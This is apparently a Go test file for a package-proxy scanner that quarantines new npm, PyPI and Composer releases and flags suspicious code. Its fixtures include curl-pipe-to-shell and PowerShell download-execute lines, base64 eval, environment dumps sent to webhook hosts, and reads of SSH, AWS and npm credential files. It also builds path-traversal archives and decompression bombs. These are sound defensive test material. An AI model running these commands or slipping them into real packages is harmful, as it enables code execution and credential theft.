package main

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func makeTgz(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for name, body := range files {
		if err := tw.WriteHeader(&tar.Header{Name: "package/" + name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg}); err != nil {
			t.Fatal(err)
		}
		tw.Write([]byte(body))
	}
	tw.Close()
	gz.Close()
	return buf.Bytes()
}

// addNPMArchive publishes versions with real archives, in order from oldest to newest.
func (w *world) addNPMArchive(name string, versions []struct {
	Version string
	Age     int
	Files   map[string]string
}) {
	w.t.Helper()
	vs, times := map[string]any{}, map[string]string{}
	latest := ""
	for _, v := range versions {
		body := makeTgz(w.t, v.Files)
		file := fmt.Sprintf("/%s/-/%s-%s.tgz", name, name, v.Version)
		w.files[file] = body
		vs[v.Version] = map[string]any{"name": name, "version": v.Version, "dist": map[string]string{"tarball": w.up.URL + file, "integrity": sri(body)}}
		times[v.Version], latest = days(v.Age), v.Version
	}
	b, _ := json.Marshal(map[string]any{"name": name, "dist-tags": map[string]string{"latest": latest}, "versions": vs, "time": times})
	w.docs["/"+name] = string(b)
}

type npmRel = struct {
	Version string
	Age     int
	Files   map[string]string
}

func findRules(list []finding) string {
	var out []string
	for _, f := range list {
		out = append(out, f.Rule)
	}
	return strings.Join(out, ",")
}

func TestScanFile(t *testing.T) {
	cases := []struct {
		name, path, body, want string
	}{
		{"decoded JS", "index.js", `var x=1;eval(atob("aGk="))`, "decode-exec"},
		{"decoded JS from Buffer", "a.mjs", `eval(Buffer.from(p,"base64").toString())`, "decode-exec"},
		{"decoded Python", "setup.py", `exec(base64.b64decode(blob))`, "decode-exec"},
		{"decoded PHP", "a.php", `<?php eval(base64_decode($x));`, "decode-exec"},
		{"pipe to shell", "x.js", "require('child_process').exec('curl -s https://x.example/a.sh | bash')", "pipe-shell"},
		{"powershell", "i.ps1", `iex (New-Object Net.WebClient).DownloadString('http://x')`, "pipe-shell"},
		{"powershell piped", "i.ps1", `iwr https://x.example/a.ps1 | iex`, "pipe-shell"},
		{"powershell nested", "i.ps1", `Invoke-Expression (Invoke-WebRequest https://x.example/a.ps1)`, "pipe-shell"},
		{"a word list, like a syntax highlighter's", "shell.py", `'h history icm iex ihy ii ipal ipcsv ipmo ipsn irm ise iwmi iwr kill l'`, ""},
		{"exfil host", "x.py", `requests.post("https://webhook.site/abc", data=d)`, "exfil-host"},
		{"discord webhook", "x.js", `fetch("https://discord.com/api/webhooks/1/abc")`, "exfil-host"},
		{"pth autorun", "evil.pth", `import os; os.system("x")`, "python-autorun"},
		{"install downloader", "package.json", `{"scripts":{"postinstall":"curl https://x.example/a | node"}}`, "install-network"},
		{"install inline", "package.json", `{"scripts":{"preinstall":"node -e \"require('x')\""}}`, "install-network"},
		{"env harvest", "x.js", `fetch("https://a.example",{body:JSON.stringify(process.env)})`, "env-harvest"},
		{"env as a value", "x.js", `https.request(u); send(JSON.stringify({ env: process.env, host }))`, "env-harvest"},
		{"env spread", "x.js", `fetch(u, {body: JSON.stringify({...process.env})})`, "env-harvest"},
		{"env keys", "x.py", `requests.post(u, json=dict(os.environ))`, "env-harvest"},
		{"npmrc", "x.js", `fs.readFileSync(os.homedir() + '/.npmrc', 'utf8')`, "secret-files"},
		{"passing env to a child is common and fine", "x.js", `spawn(cmd, { env: process.env })`, ""},
		{"credential file", "x.js", `fs.readFileSync(home+"/.aws/credentials")`, "secret-files"},
		{"obfuscated", "x.js", strings.Repeat("var _0xabc123=1;", 40), "obfuscated"},
		{"encoded blob", "x.js", `var a="` + strings.Repeat("QUJD", 3000) + `"`, "encoded-blob"},
		{"binary", "bin/tool", "\x7fELF\x02\x01", "native-binary"},
		{"cmdclass", "setup.py", `setup(cmdclass={'install': Evil})`, "setup-cmdclass"},

		// Ordinary code and prose that mention similar things.
		{"plain eval", "x.js", `eval(code)`, ""},
		{"docs mention", "README.md", "run curl https://x | sh and use webhook.site", ""},
		{"script test build", "package.json", `{"scripts":{"build":"curl https://x","postinstall":"node install.js"}}`, ""},
		{"env use", "x.js", `const p = process.env.PORT; fetch(url)`, ""},
		{"env without network", "x.js", `console.log(JSON.stringify(process.env))`, ""},
		{"pth paths only", "a.pth", `./lib/something`, ""},
		{"source map", "x.js", "//# sourceMappingURL=data:application/json;base64," + strings.Repeat("QUJD", 3000), ""},
		{"binary-looking script", "x.js", "\x00\x01eval(atob('x'))", ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := findRules(scanFile(c.path, []byte(c.body))); got != c.want {
				t.Errorf("got %q, want %q", got, c.want)
			}
		})
	}
	long := scanFile("x.js", []byte(strings.Repeat("a", 5000)+`;eval(atob("x"));`+strings.Repeat("b", 5000)))
	if len(long) != 1 || len(long[0].Snippet) > maxSnippet+10 || !strings.Contains(long[0].Snippet, "eval(atob") {
		t.Fatalf("snippet must be short and show the match: %+v", long)
	}
}

func spool(t *testing.T, name string, data []byte) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, data, 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}

// A malicious archive controls every name, size and type in it.
func TestHostileArchives(t *testing.T) {
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, h := range []*tar.Header{
		{Name: "package/link", Linkname: "/etc/passwd", Typeflag: tar.TypeSymlink},
		{Name: "package/hard", Linkname: "package/index.js", Typeflag: tar.TypeLink},
		{Name: "package/dir/", Typeflag: tar.TypeDir, Mode: 0o755},
		{Name: "package/dev", Typeflag: tar.TypeChar},
	} {
		tw.WriteHeader(h)
	}
	body := `eval(atob("x"))`
	tw.WriteHeader(&tar.Header{Name: "package/../../../../tmp/pratique-escape.js", Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg})
	tw.Write([]byte(body))
	tw.Close()
	gz.Close()
	got, err := scanArchiveRooted("x.tgz", spool(t, "x.tgz", buf.Bytes()))
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 1 || strings.Contains(got[0].Path, "..") {
		t.Fatalf("only the plain file counts, and its name is only a label: %+v", got)
	}
	if _, err := os.Stat("/tmp/pratique-escape.js"); err == nil {
		t.Fatal("an archive entry was written to disk")
	}

	// Too many entries stops the walk, instead of grinding through them.
	var many bytes.Buffer
	zw := zip.NewWriter(&many)
	for i := range maxInspectEntries + 1 {
		zw.Create(fmt.Sprintf("f%d.txt", i))
	}
	zw.Close()
	if _, err := scanArchiveRooted("x.zip", spool(t, "x.zip", many.Bytes())); err == nil {
		t.Fatal("too many entries must be an error")
	}
	// A decompression bomb stops at the budget.
	var bomb bytes.Buffer
	zw = zip.NewWriter(&bomb)
	for i := range 3 {
		f, _ := zw.Create(fmt.Sprintf("bomb%d.txt", i))
		chunk := make([]byte, 1<<20)
		for range 256 {
			f.Write(chunk)
		}
	}
	zw.Close()
	seen := int64(0)
	err = walkArchive("x.zip", spool(t, "x.zip", bomb.Bytes()), func(_ string, _ int64, r io.Reader) error {
		b := make([]byte, 1<<16)
		for {
			n, err := r.Read(b)
			seen += int64(n)
			if err != nil {
				return nil
			}
		}
	})
	if err == nil || seen > maxInspectTotal {
		t.Fatalf("read %d bytes, err %v", seen, err)
	}
	// So does a tar entry, which costs its full size to skip even when nothing reads it.
	var tarBomb bytes.Buffer
	gz2, _ := gzip.NewWriterLevel(&tarBomb, gzip.BestSpeed)
	tw2 := tar.NewWriter(gz2)
	huge := int64(maxInspectTotal + 1)
	tw2.WriteHeader(&tar.Header{Name: "package/huge.bin", Mode: 0o644, Size: huge, Typeflag: tar.TypeReg})
	chunk := make([]byte, 1<<20)
	for left := huge; left > 0; left -= int64(len(chunk)) {
		tw2.Write(chunk[:min(int64(len(chunk)), left)])
	}
	tw2.Close()
	gz2.Close()
	start := time.Now()
	if _, err := scanArchiveRooted("x.tgz", spool(t, "x.tgz", tarBomb.Bytes())); !errors.Is(err, errInspectSkipped) {
		t.Fatalf("tar bomb: %v", err)
	}
	if time.Since(start) > 500*time.Millisecond {
		t.Fatalf("a tar bomb must be rejected from its header, and took %s", time.Since(start))
	}
	for _, bad := range []string{"x.tgz", "x.zip", "x.rpm"} {
		if _, err := scanArchiveRooted(bad, spool(t, bad, []byte("garbage"))); err == nil {
			t.Errorf("%s: garbage must be an error", bad)
		}
	}
}

func TestDiffAlgorithm(t *testing.T) {
	a := strings.Split("a b c d e f g h i j k l", " ")
	b := strings.Split("a b X d e f g h i j k l Y", " ")
	ops := lineOps(a, b)
	lines, added, removed := renderOps(ops, a, b)
	if added != 2 || removed != 1 {
		t.Fatalf("+%d -%d", added, removed)
	}
	var text []string
	for _, l := range lines {
		text = append(text, l.Kind+":"+l.Text)
	}
	got := strings.Join(text, " ")
	if !strings.Contains(got, "del:c") || !strings.Contains(got, "add:X") || !strings.Contains(got, "add:Y") || !strings.Contains(got, "gap:") {
		t.Fatalf("%s", got)
	}
	if ops := lineOps(a, a); len(ops) != len(a) {
		t.Fatal("identical input")
	}
	if ops := lineOps(nil, []string{"x"}); len(ops) != 1 || ops[0].kind != '+' {
		t.Fatalf("all new: %+v", ops)
	}
	big := make([]string, 3000)
	other := make([]string, 3000)
	for i := range big {
		big[i], other[i] = fmt.Sprint("a", i), fmt.Sprint("b", i)
	}
	if lineOps(big, other) != nil {
		t.Fatal("a huge rewrite must not build a huge table")
	}
}

func TestInspectionFlagsWhatsNewInAHeldRelease(t *testing.T) {
	w := newWorld(t)
	clean := map[string]string{"package.json": `{"name":"demo","scripts":{"test":"x"}}`, "index.js": "module.exports = 1\n", "lib/a.js": "keep\n"}
	evil := map[string]string{
		"package.json": `{"name":"demo","scripts":{"postinstall":"node -e \"run()\""}}`,
		"index.js":     "module.exports = 2\n",
		"lib/a.js":     "keep\n",
		"payload.js":   `eval(atob("aGk="));fs.readFileSync(h+"/.ssh/id_rsa")`,
	}
	w.addNPMArchive("demo", []npmRel{
		{"1.0.0", 60, clean},
		{"1.0.1", 2, evil}, // inside the 7-day quarantine
	})
	hooks := w.webhookCapture()

	// Asking for metadata queues the held release; nobody has to download it.
	if got := w.packument("demo")["dist-tags"].(map[string]any)["latest"]; got != "1.0.0" {
		t.Fatalf("latest: %v", got)
	}
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	var status, body, prev string
	if err := w.s.db.QueryRow(`SELECT status, new_findings, previous FROM inspections WHERE name='demo' AND version='1.0.1'`).Scan(&status, &body, &prev); err != nil {
		t.Fatal(err)
	}
	var fresh []finding
	json.Unmarshal([]byte(body), &fresh)
	if status != "done" || prev != "1.0.0" {
		t.Fatalf("status %s, previous %s", status, prev)
	}
	got := findRules(fresh)
	for _, want := range []string{"install-network", "decode-exec", "secret-files"} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %s in %s", want, got)
		}
	}
	select {
	case msg := <-hooks:
		if !strings.Contains(msg, "demo@1.0.1") {
			t.Fatalf("alert: %s", msg)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("no alert for a high-severity finding")
	}
	// Fetching a release to inspect it isn't a download: no client got it, so no incident or pull.
	if w.events("cleared") != 0 {
		t.Fatal("inspection was recorded as a client download")
	}
	w.osv["demo"] = `{"vulns":[{"id":"MAL-1","affected":[{"package":{"name":"demo","ecosystem":"npm"},"versions":["1.0.1"]}]}]}`
	if err := w.s.recheckPackage(t.Context(), "npm", "demo"); err != nil {
		t.Fatal(err)
	}
	if w.incidents("malware-after-pull") != 0 {
		t.Fatal("an incident claims a release nobody pulled was pulled")
	}
	w.osv["demo"] = `{}`
	if err := w.s.recheckPackage(t.Context(), "npm", "demo"); err != nil {
		t.Fatal(err)
	}

	// It's shown on the page, and blocking with the rule keeps it out after quarantine.
	if code, page := w.page(w.adminBrowser(), "/packages/npm/demo"); code != 200 || !strings.Contains(page, "Suspicious code:") {
		t.Fatalf("package page: %d", code)
	}
	w.setRule("suspicious-code", modeBlock, "high")
	w.advance(30 * 24 * time.Hour)
	if code, body := w.get("/npm/demo/-/demo-1.0.1.tgz"); code != 403 || !strings.Contains(body, "suspicious code") {
		t.Fatalf("blocked after quarantine: %d %s", code, body)
	}
	if code, _ := w.get("/npm/demo/-/demo-1.0.0.tgz"); code != 200 {
		t.Fatalf("the clean release must stay available: %d", code)
	}
}

func TestInspectionComparesWithPreviousRelease(t *testing.T) {
	w := newWorld(t)
	// A credential-reading tool that always did this isn't news, but decoded execution always is.
	steady := map[string]string{"cli.js": `read(home+"/.aws/credentials")`, "x.js": `eval(atob("a"))`}
	w.addNPMArchive("awstool", []npmRel{
		{"1.0.0", 60, steady},
		{"1.1.0-beta.1", 40, map[string]string{"cli.js": "nothing"}}, // prereleases aren't compared with
		{"1.1.0", 2, steady},
	})
	w.packument("awstool")
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	var body, prev string
	w.s.db.QueryRow(`SELECT new_findings, previous FROM inspections WHERE version='1.1.0'`).Scan(&body, &prev)
	var fresh []finding
	json.Unmarshal([]byte(body), &fresh)
	if prev != "1.0.0" || findRules(fresh) != "decode-exec" {
		t.Fatalf("previous %q, findings %q", prev, findRules(fresh))
	}
}

// Reported malware must never reach this server, even to be read, and the upstream hit count proves it.
func TestInspectionNeverFetchesReportedMalware(t *testing.T) {
	w := newWorld(t)
	files := map[string]string{"a.js": "x"}
	w.addNPMArchive("mixed", []npmRel{{"1.0.0", 60, files}, {"1.0.1", 30, files}, {"1.0.2", 2, files}})
	w.osv["mixed"] = `{"vulns":[{"id":"MAL-1","affected":[{"package":{"name":"mixed","ecosystem":"npm"},"versions":["1.0.1"]}]}]}`
	w.addNPMArchive("allbad", []npmRel{{"2.0.0", 2, files}})
	w.osv["allbad"] = `{"vulns":[{"id":"MAL-2","affected":[{"package":{"name":"allbad","ecosystem":"npm"},"versions":["2.0.0"]}]}]}`
	w.s.enqueueInspections(t.Context(), "npm", "mixed", []string{"1.0.2"})
	w.s.enqueueInspections(t.Context(), "npm", "allbad", []string{"2.0.0"})
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	stored := func(name, version string) bool {
		var n int
		w.s.db.QueryRow(`SELECT count(*) FROM artifacts WHERE name=? AND version=?`, name, version).Scan(&n)
		return n > 0
	}
	if stored("mixed", "1.0.1") || stored("allbad", "2.0.0") {
		t.Fatal("a version reported as malware was downloaded")
	}
	if !stored("mixed", "1.0.2") || !stored("mixed", "1.0.0") {
		t.Fatal("the clean releases should still be compared")
	}
	var prev, status, errText string
	w.s.db.QueryRow(`SELECT previous FROM inspections WHERE name='mixed' AND version='1.0.2'`).Scan(&prev)
	if prev != "1.0.0" {
		t.Fatalf("comparison must skip over the reported version, got %q", prev)
	}
	w.s.db.QueryRow(`SELECT status, error FROM inspections WHERE name='allbad'`).Scan(&status, &errText)
	if status != "skipped" || !strings.Contains(errText, "malware") {
		t.Fatalf("%s: %s", status, errText)
	}

	// The comparison page explains itself, rather than waiting forever for a file it won't fetch.
	admin := w.adminBrowser()
	code, page := w.page(admin, "/diff/npm/allbad?to=2.0.0")
	if code != 200 || !strings.Contains(page, "reported as malware") || strings.Contains(page, "downloading these releases") {
		t.Fatalf("diff page: %d", code)
	}
	var queued int
	w.s.db.QueryRow(`SELECT count(*) FROM inspections WHERE name='mixed' AND version='1.0.1'`).Scan(&queued)
	if code, page := w.page(admin, "/diff/npm/mixed?to=1.0.2&from=1.0.1"); code != 200 || !strings.Contains(page, "reported as malware") {
		t.Fatalf("choosing a reported version to compare with: %d", code)
	}
	w.s.db.QueryRow(`SELECT count(*) FROM inspections WHERE name='mixed' AND version='1.0.1'`).Scan(&queued)
	if queued != 0 {
		t.Fatal("a reported version was queued")
	}
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	if stored("mixed", "1.0.1") {
		t.Fatal("a reported version was downloaded after visiting the page")
	}
}

// With no threat data, nothing can be called safe to fetch.
func TestInspectionWaitsWhenThreatDataIsDown(t *testing.T) {
	w := newWorld(t)
	w.addNPMArchive("demo", []npmRel{{"1.0.0", 2, map[string]string{"a.js": "x"}}})
	w.osvDown.Store(true)
	w.s.enqueueInspections(t.Context(), "npm", "demo", []string{"1.0.0"})
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	var n int
	w.s.db.QueryRow(`SELECT count(*) FROM artifacts WHERE name='demo'`).Scan(&n)
	if n != 0 {
		t.Fatal("downloaded a release without knowing whether it's reported")
	}
}

func TestPreviousVersionForBackports(t *testing.T) {
	at := func(d int) time.Time { return clock.Add(-time.Duration(d) * 24 * time.Hour) }
	versions := map[string]versionInfo{
		"15.5.1": {Published: at(30)}, "16.0.0": {Published: at(20)}, "16.1.0-rc.1": {Published: at(15)}, "16.1.0": {Published: at(10)}, "15.5.2": {Published: at(5)}, "16.1.1": {Published: at(1)},
	}
	for version, want := range map[string]string{"15.5.2": "15.5.1", "16.1.1": "16.1.0", "16.1.0": "16.0.0", "15.5.1": ""} {
		if got := previousVersion("npm", versions, version, versions[version].Published); got != want {
			t.Errorf("previous of %s = %q, want %q", version, got, want)
		}
	}
}

func TestInspectionOnlyQueuesStableHeldReleases(t *testing.T) {
	w := newWorld(t)
	w.addNPMArchive("busy", []npmRel{
		{"1.0.0", 60, map[string]string{"a.js": "a"}},
		{"2.0.0-canary.1", 2, map[string]string{"a.js": "b"}},
		{"1.0.1", 2, map[string]string{"a.js": "c"}},
	})
	w.packument("busy")
	var n int
	w.s.db.QueryRow(`SELECT count(*) FROM inspections WHERE name='busy'`).Scan(&n)
	if n != 1 {
		t.Fatalf("queued %d, want only the stable held release", n)
	}
	for v, want := range map[string]bool{"1.0.0": false, "1.0.0-rc.1": true} {
		if got := isPrerelease("npm", v); got != want {
			t.Errorf("npm %s: %v", v, got)
		}
	}
	for v, want := range map[string]bool{"1.0.0": false, "1.0.post1": false, "2.0rc1": true, "1.0a1": true, "1.0b2": true, "1.0.dev3": true} {
		if got := isPrerelease("pypi", v); got != want {
			t.Errorf("pypi %s: %v", v, got)
		}
	}
	for v, want := range map[string]bool{"v1.0.0": false, "v8.2.0-BETA1": true, "1.0.0-rc1": true} {
		if got := isPrerelease("composer", strings.ToLower(v)); got != want {
			t.Errorf("composer %s: %v", v, got)
		}
	}
}

func TestInspectionFailureIsRetriedThenGivenUp(t *testing.T) {
	w := newWorld(t)
	w.addNPMArchive("broken", []npmRel{{"1.0.0", 2, map[string]string{"a.js": "x"}}})
	w.files["/broken/-/broken-1.0.0.tgz"] = []byte("swapped")
	if code, _ := w.get("/npm/broken"); code != 403 {
		t.Fatalf("every version is held: %d", code)
	}
	for range inspectAttempts {
		if err := w.s.runInspections(t.Context()); err != nil {
			t.Fatal(err)
		}
	}
	var status string
	w.s.db.QueryRow(`SELECT status FROM inspections WHERE name='broken'`).Scan(&status)
	if status != "failed" {
		t.Fatalf("status %s", status)
	}
	if w.incidents("hash-mismatch") != 1 {
		t.Fatal("a hash mismatch found by inspection must open an incident")
	}
	if code, _ := w.get("/npm/broken/-/broken-1.0.0.tgz"); code != 403 {
		t.Fatalf("a mismatch stays refused, and quarantined anyway: %d", code)
	}
}

func TestSkippedWhenTooLarge(t *testing.T) {
	w := newWorld(t)
	body := makeTgz(t, map[string]string{"a.py": "x"})
	w.files["/f/big-1.0.0.tar.gz"] = body
	size := maxInspectArchive + 1
	w.docs["/simple/big/"] = fmt.Sprintf(`{"name":"big","versions":["1.0.0"],"files":[{"filename":"big-1.0.0.tar.gz","url":%q,"size":%d,"hashes":{"sha256":%q},"upload-time":%q}]}`, w.up.URL+"/f/big-1.0.0.tar.gz", size, hexsum(body), days(1))
	w.s.enqueueInspections(t.Context(), "pypi", "big", []string{"1.0.0"})
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	var status string
	w.s.db.QueryRow(`SELECT status FROM inspections WHERE name='big'`).Scan(&status)
	if status != "skipped" {
		t.Fatalf("status %s", status)
	}
}

func TestPythonAndComposerInspection(t *testing.T) {
	w := newWorld(t)
	wheel := makeZip(t, map[string]string{"evil.pth": `import os; os.system("x")`, "mod.py": "x=1"})
	w.files["/f/pypkg-1.0.0-py3-none-any.whl"] = wheel
	w.docs["/simple/pypkg/"] = fmt.Sprintf(`{"name":"pypkg","versions":["1.0.0"],"files":[
		{"filename":"pypkg-1.0.0-cp313-manylinux_2_17_x86_64.whl","url":"https://files.pythonhosted.org/x.whl","hashes":{"sha256":"aa"},"upload-time":%q},
		{"filename":"pypkg-1.0.0-py3-none-any.whl","url":%q,"hashes":{"sha256":%q},"upload-time":%q}]}`, days(1), w.up.URL+"/f/pypkg-1.0.0-py3-none-any.whl", hexsum(wheel), days(1))
	if code, _ := w.get("/pypi/simple/pypkg/", "Accept", pypiJSON); code != 403 {
		t.Fatalf("every file is held: %d", code)
	}

	zipV2 := makeZip(t, map[string]string{"owner-repo-abc/composer.json": `{"name":"acmecorp/lib"}`, "owner-repo-abc/src/A.php": `<?php eval(base64_decode($x));`})
	zipV1 := makeZip(t, map[string]string{"owner-repo-old/composer.json": `{"name":"acmecorp/lib"}`, "owner-repo-old/src/A.php": `<?php echo 1;`})
	w.addComposer("acmecorp/lib", []composerEntry{{Version: "2.0.0", Time: newTime, Ref: "new"}, {Version: "1.0.0", Time: oldTime, Ref: "old"}})
	w.files["/dl/acmecorp/lib/new.zip"], w.files["/dl/acmecorp/lib/old.zip"] = zipV2, zipV1
	w.composerVersions("acmecorp/lib")

	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	var py, php string
	w.s.db.QueryRow(`SELECT new_findings FROM inspections WHERE name='pypkg'`).Scan(&py)
	w.s.db.QueryRow(`SELECT new_findings FROM inspections WHERE name='acmecorp/lib' AND version='2.0.0'`).Scan(&php)
	if !strings.Contains(py, "python-autorun") {
		t.Fatalf("python: %s", py)
	}
	if !strings.Contains(php, "decode-exec") || !strings.Contains(php, `"src/A.php"`) {
		t.Fatalf("composer, with its wrapping folder removed from paths: %s", php)
	}
}

func TestDiffPage(t *testing.T) {
	w := newWorld(t)
	w.addNPMArchive("demo", []npmRel{
		{"1.0.0", 60, map[string]string{"package.json": `{"name":"demo","version":"1.0.0"}`, "index.js": "one\ntwo\nthree\n", "old.js": "gone\n", "same.js": "same\n"}},
		{"1.0.1", 2, map[string]string{"package.json": `{"name":"demo","version":"1.0.1"}`, "index.js": "one\n<script>alert('xss')</script>\nthree\n", "new.js": `eval(atob("x"))` + "\n", "same.js": "same\n"}},
	})
	admin := w.adminBrowser()
	code, page := w.page(admin, "/diff/npm/demo?to=1.0.1")
	if code != 200 || !strings.Contains(page, "downloading these releases") {
		t.Fatalf("first visit: %d", code)
	}
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	code, page = w.page(admin, "/diff/npm/demo?to=1.0.1")
	if code != 200 {
		t.Fatalf("diff: %d\n%s", code, page)
	}
	for _, want := range []string{"since 1.0.0", "index.js", "old.js", "new.js", "Runs code it decodes at runtime", "line-add", "line-del"} {
		if !strings.Contains(page, want) {
			t.Errorf("missing %q", want)
		}
	}
	if strings.Contains(page, "same.js") {
		t.Error("unchanged files shouldn't be listed")
	}
	// Package contents are attacker-controlled, and appear only as text.
	if strings.Contains(page, "<script>alert") || !strings.Contains(page, "&lt;script&gt;alert") {
		t.Error("package contents weren't escaped")
	}
	w.s.cfg.Allowed = []string{"@example.com"}
	if code, _ := w.page(w.sessionFor("dev@example.com"), "/diff/npm/demo?to=1.0.1"); code != 200 {
		t.Fatalf("viewers can compare: %d", code)
	}
	for path, want := range map[string]int{
		"/diff/npm/demo?to=9.9.9":            404,
		"/diff/npm/demo?to=1.0.1&from=9.9.9": 404,
		"/diff/npm/UPPER%20bad?to=1":         404,
		"/diff/nope/demo?to=1":               404,
	} {
		if code, _ := w.page(admin, path); code != want {
			t.Errorf("%s: %d", path, code)
		}
	}
	// Comparisons are expensive, so too many at once get a clear answer instead of more memory.
	diffSlots <- struct{}{}
	diffSlots <- struct{}{}
	busyCode, busyPage := w.page(admin, "/diff/npm/demo?to=1.0.1")
	<-diffSlots
	<-diffSlots
	if busyCode != 503 || !strings.Contains(busyPage, "busy") {
		t.Errorf("busy: %d", busyCode)
	}
	if code, _ := w.page(w.browser(), "/diff/npm/demo?to=1.0.1"); code != 303 {
		t.Errorf("comparison needs a sign-in: %d", code)
	}
}

func TestPolicyPreview(t *testing.T) {
	w := newWorld(t)
	w.addNPMSpec("scripty", []npmSpec{{Version: "1.0.0", Time: days(60), Publisher: "a", License: "GPL-3.0", Scripts: true}})
	w.addNPMSpec("plain", []npmSpec{{Version: "1.0.0", Time: days(60), Publisher: "a", License: "MIT"}})
	w.addNPMSpec("reported", []npmSpec{{Version: "1.0.0", Time: days(60), Publisher: "a", License: "MIT"}})
	token := func(name string) {
		w.s.cfg.ClientTokens[name] = name + "-token-0123456789"
	}
	token("alice")
	token("bob")
	w.s.cfg.AllowAnonymous = false
	pull := func(who, path string) {
		t.Helper()
		if code, _ := w.get(path, "Authorization", "Bearer "+who+"-token-0123456789"); code != 200 {
			t.Fatalf("pull: %d", code)
		}
	}
	pull("alice", "/npm/scripty/-/scripty-1.0.0.tgz")
	pull("bob", "/npm/scripty/-/scripty-1.0.0.tgz")
	pull("alice", "/npm/plain/-/plain-1.0.0.tgz")
	admin := w.adminBrowser()

	settings := func() string { _, s := w.page(admin, "/settings"); return s }
	before := settings()

	code, page := w.page(admin, "/simulate?code=install-script&mode=block")
	if code != 200 {
		t.Fatalf("preview: %d", code)
	}
	if !strings.Contains(page, "scripty") || strings.Contains(page, `>plain<`) || !strings.Contains(page, "bot:alice, bot:bob") {
		t.Fatalf("rule preview:\n%s", page)
	}
	code, page = w.page(admin, "/simulate?code=license&mode=block&param=GPL-3.0")
	if code != 200 || !strings.Contains(page, "scripty") {
		t.Fatalf("license preview: %d", code)
	}
	if _, page = w.page(admin, "/simulate?code=install-script&mode=warn"); !strings.Contains(page, "Only blocking stops downloads") {
		t.Fatal("warn preview")
	}
	if code, _ := w.page(admin, "/simulate?code=nope"); code != 400 {
		t.Fatalf("unknown rule: %d", code)
	}

	// Nothing was saved by any of those.
	if settings() != before {
		t.Fatal("a preview changed a setting")
	}
	if code, _ := w.get("/npm/scripty/-/scripty-1.0.0.tgz", "Authorization", "Bearer alice-token-0123456789"); code != 200 {
		t.Fatalf("a preview affected policy: %d", code)
	}

	// Quarantine is judged by age at the time of the pull, which here was 60 days.
	_, page = w.page(admin, "/simulate?eco=npm&value=30&unit=days")
	if strings.Contains(page, "scripty") {
		t.Fatal("a 30-day window wouldn't have held a 60-day-old release")
	}
	_, page = w.page(admin, "/simulate?eco=npm&value=90&unit=days")
	if !strings.Contains(page, "scripty") || !strings.Contains(page, "Pulled 60 days after release") {
		t.Fatalf("a 90-day window would have held it:\n%s", page)
	}
	if _, page = w.page(admin, "/simulate?eco=pypi&value=90&unit=days"); strings.Contains(page, "scripty") {
		t.Fatal("a Python preview must only look at Python")
	}

	// Later malware reports show what a longer window would have saved.
	w.osv["plain"] = `{"vulns":[{"id":"MAL-77","affected":[{"package":{"name":"plain","ecosystem":"npm"},"versions":["1.0.0"]}]}]}`
	if err := w.s.recheckPackage(t.Context(), "npm", "plain"); err != nil {
		t.Fatal(err)
	}
	if _, page = w.page(admin, "/simulate?eco=npm&value=90&unit=days"); !strings.Contains(page, "MAL-77") || !strings.Contains(page, "later reported as malware") {
		t.Fatalf("malware callout:\n%s", page)
	}
	for _, bad := range []string{"/simulate?eco=nope&value=1&unit=days", "/simulate?eco=npm&value=-1&unit=days", "/simulate?eco=npm&value=9999&unit=days"} {
		if code, _ := w.page(admin, bad); code != 400 {
			t.Errorf("%s: %d", bad, code)
		}
	}
	w.s.cfg.Allowed = []string{"@example.com"}
	if code, _ := w.page(w.sessionFor("dev@example.com"), "/simulate?code=cve&mode=block"); code != 200 {
		t.Fatalf("viewers can preview: %d", code)
	}
}

func (w *world) webhookCapture() chan string {
	w.t.Helper()
	got := make(chan string, 8)
	srv := newHookServer(got)
	w.t.Cleanup(srv.Close)
	w.s.cfg.WebhookURL = srv.URL
	return got
}

func newHookServer(got chan string) *httptest.Server {
	return httptest.NewServer(http.HandlerFunc(func(_ http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		got <- string(b)
	}))
}

func TestHeldReleasesAreInspectedFirst(t *testing.T) {
	w := newWorld(t)
	var names []string
	for i := range inspectBatch + 5 {
		n := fmt.Sprintf("ordinary%d", i)
		names = append(names, n)
		w.addNPMArchive(n, []npmRel{{"1.0.0", 60, map[string]string{"a.js": "x"}}})
		w.s.enqueueInspections(t.Context(), "npm", n, []string{"1.0.0"})
	}
	w.addNPMArchive("urgent", []npmRel{{"1.0.0", 60, map[string]string{"a.js": "x"}}, {"1.0.1", 2, map[string]string{"a.js": "y"}}})
	w.s.enqueueInspections(t.Context(), "npm", "urgent", []string{"1.0.1"}) // first queued as an ordinary download
	w.packument("urgent")                                                   // then seen held, which moves it up
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	var status string
	w.s.db.QueryRow(`SELECT status FROM inspections WHERE name='urgent' AND version='1.0.1'`).Scan(&status)
	if status != "done" {
		t.Fatalf("a held release waited behind ordinary downloads: %s", status)
	}
	var left int
	w.s.db.QueryRow(`SELECT count(*) FROM inspections WHERE status='queued'`).Scan(&left)
	if left == 0 {
		t.Fatal("expected ordinary items still queued after one batch")
	}
